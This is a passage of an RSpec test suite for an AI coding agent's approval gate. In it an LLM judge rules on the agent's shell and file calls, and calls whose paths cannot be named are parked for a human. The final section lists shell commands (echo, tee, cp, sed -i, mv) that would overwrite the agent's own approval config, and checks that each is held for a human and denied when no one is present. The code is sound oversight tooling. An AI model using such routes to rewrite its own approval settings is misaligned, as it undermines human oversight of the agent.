                                        root: nil, tool_use_id:), []]
          end
        end.new
        tools = Struct.new(:tool) { def fetch(_name) = tool }.new(planner)
        asking = Lain::Approval::Escalation::Surfaces.new(queue)
        judged = scripted_rung(answering("approve"))
        ladder = Lain::Approval::Escalation.new([judged], journal:, containment:, tools:, asking:)
        held = format(Lain::Approval::Escalation::UNRUNNABLE, who: "the judge", why: "cannot run /usr/bin/python3")

        pending = Sync do |task|
          ruling = task.async { ladder.rule(bash(heredoc), context) }
          task.with_timeout(1) { queue.dequeue }.tap { _1.deny(surface: "human_spec") }.tap { ruling.wait }
        end

        expect(pending.reasons.map(&:to_s)).to include(held)
      end
    end

    it "parks an opaque command the judge was never asked about, sandbox or not" do
      scripted = answering("approve")

      settled(rung(scripted, masks: sandboxed), bash(inline))

      expect(scripted.prompts).to be_empty
      expect(escalations.sole).to include("rung" => "auto", "verdict" => "abstain",
                                          "reason" => described_class::UNJUDGEABLE, "note" => unlooked)
    end

    describe "built by the board, as a chat builds it", :seam do
      let(:chronicle) { instance_double(Lain::CLI::Chronicle, record_journal: journal) }
      let(:process) { { "PATH" => "/usr/bin", "HOME" => home } }

      def board(arms, scripted)
        project = Lain::Project.new(root:, cwd: root, kind: :project, detected_by: :flag)
        Lain::CLI::Wiring::BoardBuild.for(
          chronicle:, options: { approval: "auto" }, human: Lain::CLI::Human.new(kind: :none), model: "m",
          toolset: Lain::Toolset.new([]), project:, paths: Lain::Paths.new(env: { "HOME" => home }),
          judge: JudgedSpecSupport.judge(scripted, timeout: 5),
          verdict: Lain::CLI::Wiring::BoardBuild.shell_verdict(project:, paths: Lain::Paths.new),
          arms:, masks: sandboxed,
          resolver: Lain::Shell::Executable::Resolver.new(root:, fresh: Lain::Shell::Executable::Resolver::NeverFresh),
          worker_env: Lain::WorkerEnv.new(cwd: root, env: process), child_env: Lain::Exec::ChildEnv.new(env: process)
        )
      end

      def judged_by(arms)
        scripted = answering("approve")
        board(arms, scripted).policy_switch.call(bash(inline, "cwd" => root), nil)
        scripted.prompts
      end

      it "never asks the judge about a call whose paths cannot be named" do
        expect(judged_by(Lain::CLI::Arms::DEFAULT)).to be_empty
        expect(escalations).to include(a_hash_including("reason" => described_class::UNJUDGEABLE, "note" => unlooked))
      end
    end
  end

  describe "prefetching the judge's answer" do
    let(:memo) { Lain::Approval::JudgeMemo.new }
    let(:fetched) { [:approve, nil, {}] }
    let(:prefetch) do
      Class.new do
        attr_reader :taken

        def initialize(verdict)
          @verdict = verdict
          @taken = []
        end

        def take(key, _call_id)
          @taken << key
          @verdict
        end
      end.new(fetched)
    end

    def inquiry_of(subject, effect = bash, within: context) = subject.inquiry(effect, within)

    it "describes the request it would make without asking the judge" do
      scripted = answering("approve")

      inquiry = inquiry_of(rung(scripted))

      expect([inquiry.call, scripted.prompts]).to eq(['bash({"command" => "make test"})', []])
      expect(inquiry.key).to be_a(String)
    end

    it "gives the verdict, the fault it hit and what was read when the request is asked" do
      scripted = answering("approve")

      verdict, cause, read = Sync { inquiry_of(rung(scripted)).ask.call }

      expect([verdict, cause,
              read.keys]).to eq([:approve, nil, %i[prompt_digest facts_digest request_digest latency_ms model]])
      expect(scripted.prompts.size).to eq(1)
    end

    it "tells no fault of its own when previewing a call whose facts cannot be resolved, and the gate tells 1" do
      broken = ->(*) { raise "no verdict" }
      told = Lain::Approval::Escalation::Faults.new(journal)
      live = Lain::Approval::Judge::Facts::Resolving.new(verdict: broken, stages: nil, faults: told)
      silent = Lain::Approval::Judge::Facts::Resolving.new(verdict: broken, stages: nil)
      preview = described_class::Builders.new(facts: silent)
      subject = rung(answering("approve"), facts: live, preview:)
      faults = -> { journal_records(journal_io, "escalation_fault") }

      inquiry_of(subject)
      expect(faults.call).to be_empty

      ruled(subject, bash)
      expect(faults.call.size).to eq(1)
    end

    it "keys a call apart from the same call somewhere else" do
      subject = rung(answering("approve"))
      elsewhere = context.with(worker_env: Lain::WorkerEnv.new(cwd: "#{root}/sub", env: {}))

      expect(inquiry_of(subject).key).not_to eq(inquiry_of(subject, within: elsewhere).key)
    end

    it "describes nothing for a call barred from automatic approval" do
      expect(inquiry_of(rung(answering("approve")), within: context.with(automatic_approval_barred: true))).to be_nil
    end

    it "describes nothing for a call the judge approved already" do
      subject = rung(answering("approve"), memo:)
      ruled(subject, bash)

      expect(inquiry_of(subject)).to be_nil
    end

    it "settles the call on the verdict it was handed under the request's key, asking nobody" do
      scripted = answering("deny")
      subject = rung(scripted, prefetch:)

      ruling = ruled(subject, bash)

      expect([ruling.verdict, ruling.rung, scripted.prompts]).to eq([:allow, "auto", []])
      expect(prefetch.taken).to eq([inquiry_of(subject).key])
    end

    context "when no verdict was fetched for its request" do
      let(:fetched) { nil }

      it "asks the judge itself" do
        scripted = answering("approve")

        ruling = ruled(rung(scripted, prefetch:), bash)

        expect([ruling.verdict, scripted.prompts.size]).to eq([:allow, 1])
      end
    end

    it "remembers an approval it was handed like one it asked for" do
      subject = rung(answering("deny"), prefetch:, memo:)
      2.times { ruled(subject, bash) }

      expect(prefetch.taken.size).to eq(1)
    end
  end

  describe "the project's own Ruby in a leased checkout", :seam do
    around do |example|
      Dir.mktmpdir("lain-judged-lease") do |dir|
        @base = File.realpath(dir)
        example.run
      end
    end

    let(:home) { File.join(@base, "home") }
    let(:root) { File.join(home, "project") }
    let(:checkout) { File.join(home, ".local", "state", "lain", "worktrees", "w1") }
    let(:config) { File.join(checkout, ".lain", "config.rb") }
    let(:leased) do
      context.with(worker_env: Lain::WorkerEnv.new(cwd: checkout, env: {}, checkout:), requester: "test_engineer")
    end
    let(:asked_human) { [] }
    let(:replay) { Lain::Approval::RememberedAllow.new(queue:, ledger: Lain::Sensitivity::Ledger.new) }
    let(:unlooked) { /\Athe judge did not look: .* is not a path it may weigh\z/ }

    before do
      FileUtils.mkdir_p([root, File.dirname(config)])
      File.write(config, "approval :auto\n")
    end

    def answered(subject, effect, approve: false)
      ruled(subject, effect, within: leased) do |pending|
        asked_human << pending
        approve ? pending.approve(surface: "human_spec", authority: :human) : pending.deny(surface: "human_spec")
      end
    end

    def gated?(effect)
      Lain::Sensitivity::Policy.confined_at(policy, leased).gates?(effect, cwd: checkout, within: checkout)
    end

    # @return [Array] the verdict, how many times the judge and the human were asked, and the record's note
    def parked(effect)
      scripted = answering("approve")
      ruling = answered(rung(scripted), effect)
      [ruling.verdict, scripted.prompts.size, asked_human.size, escalations.sole["note"]]
    end
    { "relative" => ".lain/config.rb", "absolute" => :config }.each do |spelling, path|
      it "lets a read_file of it by its #{spelling} spelling through, ordinary" do
        read = call("read_file", { "path" => path == :config ? config : path })

        expect(gated?(read)).to be(false)
      end

      it "weighs a bash cat of it by its #{spelling} spelling like any checkout file, asking no human" do
        scripted = answering("approve")
        ruling = ruled(rung(scripted), bash("cat #{path == :config ? config : path}", "cwd" => checkout),
                       within: leased)

        expect([ruling.verdict, asked_human.size]).to eq([:allow, 0])
      end
    end

    it "still parks a write_file of it, and never asks the judge" do
      write = call("write_file", { "path" => ".lain/config.rb", "content" => "x" })

      expect(gated?(write)).to be(true)
      expect(parked(write).first(3)).to eq([:deny, 0, 1])
    end

    ["echo x > .lain/config.rb", "tee .lain/config.rb", "cp a .lain/config.rb", "sed -i s/a/b/ .lain/config.rb",
     "mv a .lain/config.rb", "cat a > .lain/config.rb", "frobnicate .lain/config.rb"].each do |command|
      it "still parks `#{command}` for a human without asking the judge, and denies it unattended" do
        expect(parked(bash(command, "cwd" => checkout)).first(3)).to eq([:deny, 0, 1])

        scripted = answering("approve")
        unattended = ruled(rung(scripted, asking: described_class::Unattended.new),
                           bash(command, "cwd" => checkout), within: leased)

        expect([unattended.verdict, scripted.prompts.size]).to eq([:deny, 0])
      end
    end

    it "weighs `grep x .lain/config.rb` like any checkout file" do
      ruling = ruled(rung(answering("approve")), bash("grep x .lain/config.rb", "cwd" => checkout), within: leased)

      expect([ruling.verdict, asked_human.size]).to eq([:allow, 0])
    end

    it "still parks a read_file of its sibling Ruby, as protected" do
      read = call("read_file", { "path" => ".lain/services.rb" })

      expect(gated?(read)).to be(true)
      expect(parked(read)).to match([:deny, 0, 1, unlooked])
    end
  end
end
